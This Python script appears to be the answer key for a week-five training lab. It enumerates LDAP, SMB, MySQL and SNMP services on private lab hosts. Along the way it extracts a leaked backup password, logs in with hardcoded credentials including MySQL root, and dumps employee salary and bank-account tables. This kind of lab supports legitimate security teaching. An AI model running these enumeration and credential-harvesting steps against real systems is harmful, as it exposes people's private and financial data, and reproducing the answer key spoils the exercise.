#!/usr/bin/env python3
"""Week 5 solver — LDAP, SMB, MySQL and SNMP enumeration answers."""
import json
import os
import re
import socket
import subprocess
import time


def run(cmd, timeout=90, env=None):
    e = os.environ.copy()
    if env:
        e.update(env)
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout, env=e)
    return p.returncode, p.stdout, p.stderr


def wait_tcp(host, port, timeout=180):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket.create_connection((host, port), timeout=2):
                return True
        except OSError:
            time.sleep(2)
    return False


def parse_ldap(text):
    entries = []
    current = {}
    for line in text.splitlines():
        if line.startswith("#") or not line.strip():
            continue
        if line.startswith("dn:"):
            if current:
                entries.append(current)
            current = {"dn": line.split(":", 1)[1].strip()}
            continue
        m = re.match(r"^([A-Za-z0-9-]+):\s*(.*)$", line)
        if m:
            k, v = m.group(1), m.group(2).strip()
            if k in current:
                if not isinstance(current[k], list):
                    current[k] = [current[k]]
                current[k].append(v)
            else:
                current[k] = v
    if current:
        entries.append(current)
    return entries


def main():
    wait_tcp("172.22.0.10", 389)
    wait_tcp("172.22.0.12", 3306)
    wait_tcp("172.22.0.13", 445)
    time.sleep(3)
    out = {}

    # LDAP: wait for the seeded directory and anonymous read ACL
    ldap_users = []
    ldap_raw = ""
    for _ in range(60):
        rc, ldap_raw, _ = run(
            ["ldapsearch", "-x", "-LLL", "-o", "ldif-wrap=no", "-H", "ldap://172.22.0.10",
             "-b", "dc=enum,dc=lab", "(objectClass=inetOrgPerson)",
             "uid", "cn", "mail", "title", "description"]
        )
        ldap_users = parse_ldap(ldap_raw) if rc == 0 else []
        if any(u.get("uid") == "adminservice" for u in ldap_users):
            break
        time.sleep(2)
    out["ldap_users"] = ldap_users
    leaked = ""
    for u in out["ldap_users"]:
        if u.get("uid") == "adminservice":
            leaked = u.get("description", "")
    m = re.search(r"backup password is ([^\s]+)", leaked)
    out["ldap_leaked_backup_password"] = m.group(1) if m else ""

    # SMB
    _, shares, _ = run(["smbclient", "-L", "//172.22.0.13", "-N"])
    out["smb_share_listing"] = shares.strip()
    _, welcome, _ = run(
        ["bash", "-lc", "smbclient //172.22.0.13/public -N -c 'get WELCOME.txt /tmp/w5_welcome.txt' >/dev/null 2>&1; cat /tmp/w5_welcome.txt 2>/dev/null"]
    )
    out["smb_public_welcome"] = welcome.strip()
    _, staff, _ = run(
        ["bash", "-lc", "smbclient //172.22.0.13/staff -U 'jdoe%Summer2024!' -c 'get staff_roster.txt /tmp/w5_staff.txt' >/dev/null 2>&1; cat /tmp/w5_staff.txt 2>/dev/null"]
    )
    out["smb_staff_roster"] = staff.strip()
    _, enum_out, _ = run(["bash", "-lc", "command -v enum4linux >/dev/null && timeout 25 enum4linux -S 172.22.0.13 2>/dev/null | head -40 || true"], timeout=40)
    out["enum4linux_shares_excerpt"] = enum_out.strip()

    # MySQL: wait until the entrypoint finishes initialising and queries work
    msql = ["mysql", "--skip-ssl", "-h", "172.22.0.12", "-u", "root", "-penumR0ot", "-N", "-B", "-e"]
    for _ in range(90):
        rc, _, _ = run(msql + ["SELECT 1;"])
        if rc == 0:
            break
        time.sleep(2)
    _, dbs, _ = run(msql + ["SHOW DATABASES;"])
    out["mysql_databases"] = [x for x in dbs.splitlines() if x.strip()]
    _, tables, _ = run(msql + ["SHOW TABLES FROM employees;"])
    out["mysql_tables"] = [x for x in tables.splitlines() if x.strip()]
    _, cfg, _ = run(msql + ["SELECT cfg_key, cfg_value FROM employees.system_config;"])
    out["mysql_system_config"] = [line.split("\t") for line in cfg.splitlines() if line.strip()]
    _, employees, _ = run(msql + ["SELECT username, full_name, department, title FROM employees.employees;"])
    out["mysql_employees"] = [line.split("\t") for line in employees.splitlines() if line.strip()]
    _, salaries, _ = run(msql + ["SELECT employee_id, annual_salary, bank_account FROM employees.salaries;"])
    out["mysql_salaries"] = [line.split("\t") for line in salaries.splitlines() if line.strip()]
    out["mysql_backup_pw"] = next(
        (row[1] for row in out["mysql_system_config"] if len(row) > 1 and row[0] == "backup_pw"), ""
    )

    # SNMP (numeric OIDs so no external MIB download is needed)
    env = {"MIBS": ""}
    _, sysgrp, _ = run(
        ["snmpwalk", "-v2c", "-c", "public", "-On", "172.22.0.14", "1.3.6.1.2.1.1"],
        env=env,
    )
    out["snmp_system"] = sysgrp.strip()
    _, ifdescr, _ = run(
        ["snmpwalk", "-v2c", "-c", "public", "-On", "172.22.0.14", "1.3.6.1.2.1.2.2.1.2"],
        env=env,
    )
    out["snmp_interfaces"] = [l for l in ifdescr.splitlines() if l.strip()]
    out["snmp_interface_count"] = len(out["snmp_interfaces"])
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
